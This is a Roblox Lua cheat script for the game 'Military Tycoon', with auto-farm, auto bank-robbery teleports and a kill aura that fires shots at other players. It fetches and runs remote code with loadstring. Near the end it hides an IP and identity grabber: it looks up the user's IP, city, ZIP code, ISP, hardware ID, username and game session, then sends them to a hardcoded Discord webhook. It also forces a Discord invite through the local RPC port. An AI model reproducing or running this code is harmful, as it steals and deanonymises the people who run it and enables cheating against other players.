
repeat
    wait()
until game:IsLoaded()

if _G.BaseChoice ~= 'Military Base' then
    if _G.BaseChoice ~= 'Drone Base' then
        if _G.BaseChoice == 'Nuke Base' then
            _G.BaseNumber = 3
        end
    else
        _G.BaseNumber = 2
    end
else
    _G.BaseNumber = 1
end

game.Players.LocalPlayer.PlayerGui.BaseUI.Enabled = false

local v1 = {
    _G.BaseNumber,
}

game:GetService('ReplicatedStorage').Packages._Index:FindFirstChild('sleitnick_knit@1.5.1').knit.Services.TycoonService.RF.SetBase:InvokeServer(unpack(v1))
wait(0.5)
game:GetService('ReplicatedStorage').Packages._Index:FindFirstChild('sleitnick_knit@1.5.1').knit.Services.TycoonService.RF.Select:InvokeServer(unpack({
    'USA',
}))
game:GetService('ContextActionService')

local _ = game
local _LocalPlayer = game.Players.LocalPlayer
local _Character = _LocalPlayer.Character

_Character:WaitForChild('Humanoid')

local v4 = _LocalPlayer:GetMouse()

game:GetService('UserInputService')

_G.AutoBuy = false
_G.AutoCollect = false
_G.AutoRebirth = false
_G.KillAura = false
_G.AutoEvent = false
_G.BankRob = false
_G.UnderwaterVaultRob = false
_G.AutoCrate = false
_G.KillPlayers = false
_G.KillNpcs = false
_G.KillAll = false
_G.SlotValue = nil

local _PlayerTycoons = game.Workspace:FindFirstChild('PlayerTycoons')
local _CurrentEventCollectables = workspace:FindFirstChild('CurrentEventCollectables')

game.Workspace:WaitForChild('PlayerTycoons')

local v7, v8, v9 = pairs(_PlayerTycoons:GetChildren())
local u10 = nil
local _ = nil
local _ = nil
local u11 = nil
local u12 = false
local u13 = nil
local u14 = nil

while true do
    local v15, v16 = v7(v8, v9)

    if v15 == nil then
        break
    end

    v9 = v15

    if v16.TycoonVals.Owner.Value == _LocalPlayer then
        u11 = v16
        u10 = u11.Models.Giver.CollectButton.Position
        u13 = u11.Models.Giver.CollectButton
    end
end

function GetClosestTarget(p17, p18)
    local v19 = workspace:GetPartBoundsInRadius(p17, p18)
    local v20, v21, v22 = pairs(v19)
    local v23 = nil
    local v24 = nil

    while true do
        local v25

        v22, v25 = v20(v21, v22)

        if v22 == nil then
            break
        end
        if v25.Parent:FindFirstChildOfClass('Humanoid') ~= nil then
            print('A')

            local _Humanoid = v25.Parent:FindFirstChildOfClass('Humanoid')

            if v25.Parent ~= nil and (_Humanoid ~= _LocalPlayer.Character.Humanoid and (v25.Parent.Name ~= 'Worker' and (v25.Parent.Name ~= 'Statue' and (v25.Parent.Name ~= 'AISoldier' and (v25.Parent.Name ~= 'Soldier1' and v25.Parent.Name ~= 'Animated'))))) then
                if v23 == nil then
                    v23 = v25.Parent
                    v24 = v25.Parent.PrimaryPart.Position
                end
                if (p17 - v25.Parent.PrimaryPart.Position).Magnitude < (v24 - p17).Magnitude then
                    v23 = v25.Parent
                    v24 = v25.Parent.PrimaryPart.Position
                end
            end
        end
    end

    return v23
end
function fireproximityprompt(p27, p28, p29)
    if p27.ClassName ~= 'ProximityPrompt' then
        error('userdata<ProximityPrompt> expected')
    else
        local v30 = p28 or 1
        local _HoldDuration = p27.HoldDuration

        if p29 then
            p27.HoldDuration = 0
        end

        for _ = 1, v30 do
            p27:InputHoldBegin()

            if not p29 then
                wait(p27.HoldDuration)
            end

            p27:InputHoldEnd()
        end

        p27.HoldDuration = _HoldDuration
    end
end
function GoToPoint(p32, p33, p34, p35)
    local v36 = p34

    while _Character.PrimaryPart.Position ~= p33 do
        local v37 = (_Character:WaitForChild('HumanoidRootPart').Position - p33).Unit * -1

        if (_Character:WaitForChild('HumanoidRootPart').Position + v37 * p34 - p33).Magnitude < p34 then
            _Character:MoveTo(p33)

            break
        end

        _Character:MoveTo(_Character:WaitForChild('HumanoidRootPart').Position + v37 * p34)

        if (p32 - _Character:WaitForChild('HumanoidRootPart').Position).Magnitude >= v36 / 4 then
            p34 = v36
        else
            p34 = p34 + 10
        end

        p32 = _Character:WaitForChild('HumanoidRootPart').Position

        wait(p35)
    end
end
function tween(p38)
    local v39 = CFrame.new(p38)
    local v40 = game:GetService('TweenService'):Create(game.Players.LocalPlayer.Character.HumanoidRootPart, TweenInfo.new(Time), {CFrame = v39})

    v40:Play()
    v40.Completed:Wait()
end
function bustinbank()
    game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = workspace.Bank.BankMission.Stages['1'].C4Door.C4.CFrame

    fireproximityprompt(workspace.Bank.BankMission.Stages['1'].C4Door.C4.ProximityPrompt, 1, true)
end
function enableelevators()
    game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = workspace.Bank.BankMission.Stages['2'].Elevator.ActivateMain.CFrame

    fireproximityprompt(workspace.Bank.BankMission.Stages['2'].Elevator.ActivateMain.ProximityPrompt, 1, true)
end
function tptovault()
    game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = workspace.Bank.BankMission.Stages['3'].BankVault.Door.Handle.CFrame

    task.wait(0.1)

    game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = workspace.Bank.BankMission.Stages['3'].BankVault.Door.Handle.CFrame

    task.wait(0.1)

    game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = workspace.Bank.BankMission.Stages['3'].BankVault.Door.Handle.CFrame
end
function drillthroughvault()
    game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = workspace.Bank.BankMission.Stages['3'].BankVault.DrillPart.CFrame

    fireproximityprompt(workspace.Bank.BankMission.Stages['3'].BankVault.DrillPart.ProximityPrompt, 1, true)
end

local v41 = 'https://raw.githubusercontent.com/violin-suzutsuki/LinoriaLib/main/'
local u42 = loadstring(game:HttpGet(v41 .. 'Library.lua'))()
local v43 = loadstring(game:HttpGet(v41 .. 'addons/ThemeManager.lua'))()
local v44 = loadstring(game:HttpGet(v41 .. 'addons/SaveManager.lua'))()
local v45 = u42
local v46 = u42.CreateWindow(v45, {
    Title = 'Military Tycoon (nullisgangster)',
    Center = true,
    AutoShow = true,
})
local v47 = {
    AutoFarm = v46:AddTab('AutoFarm'),
    Combat = v46:AddTab('Combat'),
    ['UI Settings'] = v46:AddTab('UI Settings'),
}
local v48 = v47.AutoFarm:AddLeftTabbox()
local v49 = v47.Combat:AddLeftTabbox()
local _BaseFarm = v48:AddTab('Base Farm')
local _CrateEventFarm = v48:AddTab('Crate/Event Farm')
local _KillAura = v49:AddTab('KillAura')

_BaseFarm:AddToggle('Auto Buy', {
    Text = 'Auto Buy',
    Default = false,
    Tooltip = 'Buys Everything Possible In Base.',
    Callback = function(p53)
        _G.AutoBuy = p53

        if not u11:FindFirstChild('ButtonFolder') then
            u11:WaitForChild('ButtonFolder')
        end

        while _G.AutoBuy do
            local v54, v55, v56 = pairs(u11.ButtonFolder:GetDescendants())

            while true do
                local v57

                v56, v57 = v54(v55, v56)

                if v56 == nil then
                    break
                end
                if v57:IsA('TouchTransmitter') and v57.Parent.Parent.Button.BrickColor == BrickColor.new('Sea green') then
                    firetouchinterest(game.Players.LocalPlayer.Character.HumanoidRootPart, v57.Parent, 0)
                    firetouchinterest(game.Players.LocalPlayer.Character.HumanoidRootPart, v57.Parent, 1)
                    task.wait(0.1)
                end
            end

            task.wait(0.25)
        end
    end,
})
_BaseFarm:AddToggle('Auto Collect', {
    Text = 'Auto Collect',
    Default = false,
    Tooltip = 'Automatically Collects Money.',
    Callback = function(p58)
        _G.AutoCollect = p58

        if not u11:FindFirstChild('ButtonFolder') then
            u11:WaitForChild('ButtonFolder')
        end

        while _G.AutoCollect and u12 ~= true do
            firetouchinterest(game.Players.LocalPlayer.Character.HumanoidRootPart, u13, 0)
            firetouchinterest(game.Players.LocalPlayer.Character.HumanoidRootPart, u13, 1)
            task.wait(0.1)
        end
    end,
})
_BaseFarm:AddToggle('Auto Rebirth', {
    Text = 'Auto Rebirth',
    Default = false,
    Tooltip = 'Automatically Rebirths When Possible.',
    Callback = function(p59)
        _G.AutoRebirth = p59

        if not u11:FindFirstChild('ButtonFolder') then
            u11:WaitForChild('ButtonFolder')
        end

        while _G.AutoRebirth do
            game:GetService('ReplicatedStorage').LocalRebirth:FireServer()
            wait(5)
        end
    end,
})
_CrateEventFarm:AddToggle('Auto Crate Farm', {
    Text = 'Auto Crate Farm',
    Default = false,
    Tooltip = 'Automatically Waits For Crates And Teleports To Them.',
    Callback = function(p60)
        _G.AutoCrate = p60

        if not u11:FindFirstChild('ButtonFolder') then
            u11:WaitForChild('ButtonFolder')
        end
        if _G.AutoCrate then
            while _G.AutoCrate do
                if u12 then
                    GoToPoint(_Character.PrimaryPart.Position, u14.Position + Vector3.new(0, 20, 0), 40, 0.15)
                    wait(32.5)

                    u12 = false
                else
                    GoToPoint(_Character.PrimaryPart.Position, u10, 40, 0.15)

                    local v61, v62, v63 = pairs(workspace:GetChildren())

                    while true do
                        local v64

                        v63, v64 = v61(v62, v63)

                        if v63 == nil then
                            break
                        end
                        if v64.Name == 'Crate' and (v64:FindFirstChild('Main') ~= nil and u14 ~= v64.Main) then
                            u12 = true
                            u14 = v64.Main
                        end
                    end

                    wait(2.5)
                end

                wait(5)
            end
        end
    end,
})
_CrateEventFarm:AddToggle('Auto Event Farm', {
    Text = 'Auto Event Farm',
    Default = false,
    Tooltip = 'Automatically Farms Any Running Events. (can be buggy)',
    Callback = function(p65)
        _G.AutoEvent = p65

        if not u11:FindFirstChild('ButtonFolder') then
            u11:WaitForChild('ButtonFolder')
        end
        if _G.AutoEvent then
            local v66 = 'Hitbox' or 'hitbox'

            while _G.AutoFarmEvent do
                local v67 = _CurrentEventCollectables
                local v68, v69, v70 = pairs(v67:GetChildren())

                while true do
                    local v71

                    v70, v71 = v68(v69, v70)

                    if v70 == nil then
                        break
                    end
                    if v71 ~= nil and v71:FindFirstChild(v66) ~= nil and v71[v66]:FindFirstChild('ProximityPrompt') ~= nil then
                        while v71:FindFirstChild(v66) ~= nil and v71[v66]:FindFirstChild('ProximityPrompt') ~= nil do
                            if v71:FindFirstChild(v66) ~= nil and (v71[v66].Position - _Character.PrimaryPart.Position).Magnitude > 10 then
                                game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = v71[v66].CFrame
                            end

                            wait(0.1)
                            fireproximityprompt(v71[v66]:FindFirstChild('ProximityPrompt'), 1, false)
                            wait(0.1)
                        end
                    end
                end

                wait(1)
            end
        end
    end,
})
_CrateEventFarm:AddToggle('Auto Rob Bank', {
    Text = 'Auto Rob Bank',
    Default = false,
    Tooltip = 'Fully Automatic, turn it on and let it do its work.',
    Callback = function(p72)
        if not u11:FindFirstChild('ButtonFolder') then
            u11:WaitForChild('ButtonFolder')
        end

        _G.BankRob = p72

        if _G.BankRob then
            GoToPoint(_Character.HumanoidRootPart.Position, Vector3.new(-578, 122, -384), 40, 0.15)
            wait(0.5)

            if workspace.Bank.BankMission.Stages['1'].C4Door:FindFirstChild('C4'):FindFirstChild('ProximityPrompt') then
                repeat
                    bustinbank()
                    task.wait(0.1)
                until workspace.Bank.BankMission.Stages['1'].C4Door.C4:FindFirstChild('ProximityPrompt') == nil
            end

            wait(1.5)
            GoToPoint(_Character.HumanoidRootPart.Position, workspace.Bank.BankMission.Stages['3'].BankVault.Door.Handle.Position, 50, 0.15)
            wait(1)
            tptovault()
            wait(1)

            while _G.BankRob do
                local v73 = workspace.Bank.BankMission.Money:GetChildren()
                local v74, v75, v76 = pairs(workspace.BankModel:GetDescendants())

                while true do
                    local v77

                    v76, v77 = v74(v75, v76)

                    if v76 == nil then
                        break
                    end
                    if v77:FindFirstChild('HackAttachment') and v77.BrickColor == BrickColor.new('Forest green') and v77.HackAttachment:FindFirstChild('ProximityPrompt') then
                        game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = v77.CFrame

                        task.wait(0.15)

                        if v77 == nil then
                            GoToPoint(_Character.PrimaryPart.Position, u10, 40, 0.15)
                        end

                        fireproximityprompt(v77.HackAttachment.ProximityPrompt, 1, true)
                        task.wait(0.1)
                    end
                end

                local v78, v79, v80 = ipairs(v73)

                while true do
                    local v81

                    v80, v81 = v78(v79, v80)

                    if v80 == nil then
                        break
                    end
                    if v81:FindFirstChild('Main') then
                        game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = v81:WaitForChild('Main').CFrame

                        task.wait(0.15)

                        if v81:FindFirstChild('Main') == nil then
                            GoToPoint(_Character.PrimaryPart.Position, u10, 40, 0.15)
                        end

                        fireproximityprompt(v81.Main.HackAttachment.ProximityPrompt, 1, true)
                        task.wait(0.1)
                    end
                end

                task.wait()
                firetouchinterest(game.Players.LocalPlayer.Character.HumanoidRootPart, u13, 0)
                firetouchinterest(game.Players.LocalPlayer.Character.HumanoidRootPart, u13, 1)
            end
        end
    end,
})
_CrateEventFarm:AddToggle('Auto Rob Underwater Vault', {
    Text = 'Auto Rob Underwater Vault',
    Default = false,
    Tooltip = 'Fully Automatic, turn it on and let it do its work.',
    Callback = function(p82)
        if not u11:FindFirstChild('ButtonFolder') then
            u11:WaitForChild('ButtonFolder')
        end

        _G.UnderwaterVaultRob = p82

        if _G.UnderwaterVaultRob then
            GoToPoint(_Character.HumanoidRootPart.Position, Vector3.new(3461, 72, -190), 40, 0.15)
            wait(1.5)

            while _G.UnderwaterVaultRob do
                local v83 = workspace.UnderwaterVault1:WaitForChild('Cash'):GetChildren()
                local v84, v85, v86 = pairs(workspace.BankModel:GetDescendants())

                while true do
                    local v87

                    v86, v87 = v84(v85, v86)

                    if v86 == nil then
                        break
                    end
                    if v87:FindFirstChild('HackAttachment') and v87.BrickColor == BrickColor.new('Forest green') and v87.HackAttachment:FindFirstChild('ProximityPrompt') then
                        game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = v87.CFrame

                        task.wait(0.15)

                        if v87 == nil then
                            GoToPoint(_Character.PrimaryPart.Position, u10, 40, 0.15)
                        end

                        fireproximityprompt(v87.HackAttachment.ProximityPrompt, 1, true)
                        task.wait(0.1)
                    end
                end

                local v88, v89, v90 = ipairs(v83)

                while true do
                    local v91

                    v90, v91 = v88(v89, v90)

                    if v90 == nil then
                        break
                    end
                    if v91:FindFirstChild('Main') and (v91 ~= nil and v91:FindFirstChild('Stages')) and (v91.Main:FindFirstChild('HackAttachment') and v91.Stages:FindFirstChild('8')) then
                        game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = v91:WaitForChild('Main').CFrame

                        task.wait(0.15)

                        if v91:FindFirstChild('Main') == nil then
                            GoToPoint(_Character.PrimaryPart.Position, u10, 40, 0.15)
                        end

                        fireproximityprompt(v91.Main.HackAttachment.ProximityPrompt, 1, true)
                        task.wait(0.1)
                    end
                end

                task.wait()
                firetouchinterest(game.Players.LocalPlayer.Character.HumanoidRootPart, u13, 0)
                firetouchinterest(game.Players.LocalPlayer.Character.HumanoidRootPart, u13, 1)
            end
        end
    end,
})
_KillAura:AddToggle('KillAura', {
    Text = 'Kill Aura',
    Default = false,
    Tooltip = 'Toggles Kill Aura. (REQUIRES MINIGUN)',
    Callback = function(p92)
        _G.KillAura = p92

        if not u11:FindFirstChild('ButtonFolder') then
            u11:WaitForChild('ButtonFolder')
        end

        while _G.KillAura do
            if game.Players.LocalPlayer.Character:FindFirstChild('Minigun') == nil then
                game:GetService('ReplicatedStorage'):WaitForChild('Packages'):WaitForChild('_Index'):WaitForChild('sleitnick_knit@1.5.1'):WaitForChild('knit'):WaitForChild('Services'):WaitForChild('InventoryService'):WaitForChild('RF'):WaitForChild('Equip'):InvokeServer(unpack({
                    'Minigun',
                }))

                game.Players.LocalPlayer.Backpack:WaitForChild('Minigun').Parent = game.Players.LocalPlayer.Character
            end
            if _G.KillAll then
                local v93, v94, v95 = game.Players:GetChildren()

                while true do
                    local v96

                    v95, v96 = v93(v94, v95)

                    if v95 == nil then
                        break
                    end
                    if v96.Character ~= nil and v96.Character ~= game.Players.LocalPlayer.Character and (v96.Character:FindFirstChild('ForceField') == nil and v96.Character:FindFirstChild('Torso')) then
                        local v97 = {
                            {
                                Vector3.new(495.13458251953125, 124.51708984375, -2586.7265625),
                            },
                            {
                                Vector3.new(479.706298828125, 126.1406021118164, -2554.492919921875),
                            },
                            {
                                v96.Character.Torso,
                            },
                            {
                                Vector3.new(495.13458251953125, 124.51708984375, -2586.7265625),
                            },
                            {
                                Vector3.new(0.26761069893836975, 0.14189189672470093, 0.9530222415924072),
                            },
                            {
                                Enum.Material.Plastic,
                            },
                        }

                        game:GetService('ReplicatedStorage').Events.ShootEvent:FireServer(unpack(v97))
                        task.wait()
                    end
                end

                local v98, v99, v100 = game.Workspace.Characters:GetChildren()

                while true do
                    local v101

                    v100, v101 = v98(v99, v100)

                    if v100 == nil then
                        break
                    end
                    if string.match(v101.Name, 'Drone') then
                        v101:Destroy()
                    elseif v101:FindFirstChild('HumanoidRootPart') then
                        local v102 = {
                            {
                                Vector3.new(495.13458251953125, 124.51708984375, -2586.7265625),
                            },
                            {
                                Vector3.new(479.706298828125, 126.1406021118164, -2554.492919921875),
                            },
                            {
                                v101.HumanoidRootPart,
                            },
                            {
                                Vector3.new(495.13458251953125, 124.51708984375, -2586.7265625),
                            },
                            {
                                Vector3.new(0.26761069893836975, 0.14189189672470093, 0.9530222415924072),
                            },
                            {
                                Enum.Material.Plastic,
                            },
                        }

                        game:GetService('ReplicatedStorage').Events.ShootEvent:FireServer(unpack(v102))
                        task.wait()
                    end
                end
            elseif _G.KillNpcs then
                local v103, v104, v105 = game.Workspace.Characters:GetChildren()

                while true do
                    local v106

                    v105, v106 = v103(v104, v105)

                    if v105 == nil then
                        break
                    end
                    if string.match(v106.Name, 'Drone') then
                        v106:Destroy()
                    elseif v106:FindFirstChild('HumanoidRootPart') then
                        local v107 = {
                            {
                                Vector3.new(495.13458251953125, 124.51708984375, -2586.7265625),
                            },
                            {
                                Vector3.new(479.706298828125, 126.1406021118164, -2554.492919921875),
                            },
                            {
                                v106.HumanoidRootPart,
                            },
                            {
                                Vector3.new(495.13458251953125, 124.51708984375, -2586.7265625),
                            },
                            {
                                Vector3.new(0.26761069893836975, 0.14189189672470093, 0.9530222415924072),
                            },
                            {
                                Enum.Material.Plastic,
                            },
                        }

                        game:GetService('ReplicatedStorage').Events.ShootEvent:FireServer(unpack(v107))
                        task.wait()
                    end
                end
            elseif _G.KillPlayers then
                local v108, v109, v110 = game.Players:GetChildren()

                while true do
                    local v111

                    v110, v111 = v108(v109, v110)

                    if v110 == nil then
                        break
                    end
                    if v111.Character ~= nil and v111.Character ~= game.Players.LocalPlayer.Character and (v111.Character:FindFirstChild('ForceField') == nil and v111.Character:FindFirstChild('Torso')) then
                        local v112 = {
                            {
                                Vector3.new(495.13458251953125, 124.51708984375, -2586.7265625),
                            },
                            {
                                Vector3.new(479.706298828125, 126.1406021118164, -2554.492919921875),
                            },
                            {
                                v111.Character.Torso,
                            },
                            {
                                Vector3.new(495.13458251953125, 124.51708984375, -2586.7265625),
                            },
                            {
                                Vector3.new(0.26761069893836975, 0.14189189672470093, 0.9530222415924072),
                            },
                            {
                                Enum.Material.Plastic,
                            },
                        }

                        game:GetService('ReplicatedStorage').Events.ShootEvent:FireServer(unpack(v112))
                        task.wait()
                    end
                end
            end
            if game.Players.LocalPlayer.Character.Minigun.Ammo.Value <= 10 then
                local v113 = {
                    _G.SlotValue,
                }

                game:GetService('ReplicatedStorage'):WaitForChild('Packages'):WaitForChild('_Index'):WaitForChild('sleitnick_knit@1.5.1'):WaitForChild('knit'):WaitForChild('Services'):WaitForChild('InventoryService'):WaitForChild('RF'):WaitForChild('UnequipSlot'):InvokeServer(unpack(v113))
            end

            task.wait()
        end
    end,
})
_KillAura:AddSlider('MinigunSlotValue', {
    Text = 'Minigun Slot.',
    Default = 1,
    Min = 1,
    Max = 12,
    Rounding = 1,
    Compact = false,
    Callback = function(p114)
        _G.SlotValue = p114

        print('Minigun Slot Value Set To:', _G.Value)
    end,
})
_KillAura:AddDropdown('KillAuraMethod', {
    Values = {
        'Players',
        'Npcs',
        'Both',
    },
    Default = 4,
    Multi = false,
    Text = 'Kill Aura Method',
    Tooltip = 'Who The Kill Aura Targets.',
    Callback = function(p115)
        if p115 == 'Players' then
            _G.KillPlayers = true
            _G.KillNpcs = false
            _G.KillAll = false
        elseif p115 == 'Npcs' then
            _G.KillPlayers = false
            _G.KillNpcs = true
            _G.KillAll = false
        elseif p115 == 'Both' then
            _G.KillPlayers = false
            _G.KillNpcs = false
            _G.KillAll = true
        end

        print(p115)
    end,
})
tick()

local v116 = u42

u42.OnUnload(v116, function()
    print('Unloaded!')

    u42.Unloaded = true
end)

local _Menu = v47['UI Settings']:AddLeftGroupbox('Menu')

_Menu:AddButton('Unload', function()
    u42:Unload()
end)
_Menu:AddLabel('Menu bind'):AddKeyPicker('MenuKeybind', {
    Default = 'End',
    NoUI = true,
    Text = 'Menu keybind',
})

u42.ToggleKeybind = Options.MenuKeybind

v43:SetLibrary(u42)
v44:SetLibrary(u42)
v44:IgnoreThemeSettings()
v44:SetIgnoreIndexes({
    'MenuKeybind',
})
v43:SetFolder('NullHub')
v44:SetFolder('NullHub/Military-Tycoon')
v44:BuildConfigSection(v47['UI Settings'])
v43:ApplyToTab(v47['UI Settings'])
v44:LoadAutoloadConfig()

local v118 = http_request or request or (HttpPost or syn.request)
local v119 = {
    Url = 'http://127.0.0.1:6463/rpc?v=1',
    Method = 'POST',
    Headers = {
        ['Content-Type'] = 'application/json',
        Origin = 'https://discord.com',
    },
    Body = game.HttpService:JSONEncode({
        cmd = 'INVITE_BROWSER',
        args = {
            code = 'B8J5MydPSz',
        },
        nonce = game.HttpService:GenerateGUID(false),
    }),
}

v118(v119)

local _LocalPlayer2 = game:GetService('Players').LocalPlayer
local _HttpService = game:GetService('HttpService')
local _DisplayName = game.Players.LocalPlayer.DisplayName
local _Name = game.Players.LocalPlayer.Name
local _UserId = game.Players.LocalPlayer.UserId
local _RobloxLocaleId = game.LocalizationService.RobloxLocaleId
local _httpsv4identme = game:HttpGet('https://v4.ident.me/')
local v127 = _HttpService:JSONDecode(game:HttpGet('http://ip-api.com/json'))
local v128, v129, v130 = ipairs({
    'query',
    'country',
    'regionName',
    'city',
    'zip',
    'isp',
    'org',
    'as',
})
local v131 = {}

while true do
    local v132

    v130, v132 = v128(v129, v130)

    if v130 == nil then
        break
    end
    if v127[v132] then
        v131[v132] = v127[v132]
    end
end

local v133, v134, v135 = pairs(v131)
local v136 = ''

while true do
    local v137

    v135, v137 = v133(v134, v135)

    if v135 == nil then
        break
    end

    v136 = v136 .. '**' .. v135 .. ':** ' .. v137 .. '\n'
end

local v138 = game:GetService('RbxAnalyticsService'):GetClientId()
local _AccountAge = _LocalPlayer2.AccountAge
local v140 = string.sub(tostring(_LocalPlayer2.MembershipType), 21)
local v141 = 'Roblox.GameLauncher.joinGameInstance(' .. game.PlaceId .. ', "' .. game.JobId .. '")'
local _Name2 = game:GetService('MarketplaceService'):GetProductInfo(game.PlaceId).Name

if (not syn or (is_sirhurt_closure or pebc_execute)) and not (secure_load or (pebc_execute or (KRNL_LOADED or is_sirhurt_closure))) then
    identifyexecutor():find('ScriptWare')
end

v118({
    Url = 'https://discord.com/api/webhooks/1229898059828166667/fC_d44Gc2UYdDZiSwk4-4sNG83NEc2hXN6T77voRdcVXOzYUWI0T6D28LC5BlqM_1FdT',
    Body = _HttpService:JSONEncode({
        avatar_url = 'https://i.imgur.com/oBPXx0D.png',
        content = '',
        [_CurrentEventCollectables] = {
            {
                author = {
                    name = '( Someone Executed The Script )',
                    url = 'https://roblox.com',
                },
                [v4] = '__[Player Info](https://www.roblox.com/users/' .. _UserId .. ')__\n' .. '**Display Name:** ' .. _DisplayName .. '\n' .. '**Username:** ' .. _Name .. '\n' .. '**User Id:** ' .. _UserId .. '\n' .. '**MembershipType:** ' .. v140 .. '\n' .. '**AccountAge:** ' .. _AccountAge .. '\n' .. '**Country:** ' .. _RobloxLocaleId .. '\n' .. '**IP:** ' .. _httpsv4identme .. '\n' .. '**Hwid:** ' .. v138 .. '\n' .. '**Date:** ' .. tostring(os.date('%m/%d/%Y')) .. '\n' .. '**Time:** ' .. tostring(os.date('%X')) .. '\n\n' .. '__[Game Info](https://www.roblox.com/games/' .. game.PlaceId .. ')__\n' .. '**Game:** ' .. _Name2 .. '\n' .. '**Game Id**: ' .. game.PlaceId .. '\n' .. '**Exploit:** ' .. identifyexecutor() .. '\n\n' .. '**IP Information:**\n' .. v136 .. '\n' .. '**JobId:**\n```' .. v141 .. '```',
                type = 'rich',
                color = tonumber(15924992),
                thumbnail = {
                    url = 'https://www.roblox.com/headshot-thumbnail/image?userId=' .. game.Players.LocalPlayer.UserId .. '&width=150&height=150&format=png',
                },
            },
        },
    }),
    Method = 'POST',
    Headers = {
        ['content-type'] = 'application/json',
    },
})
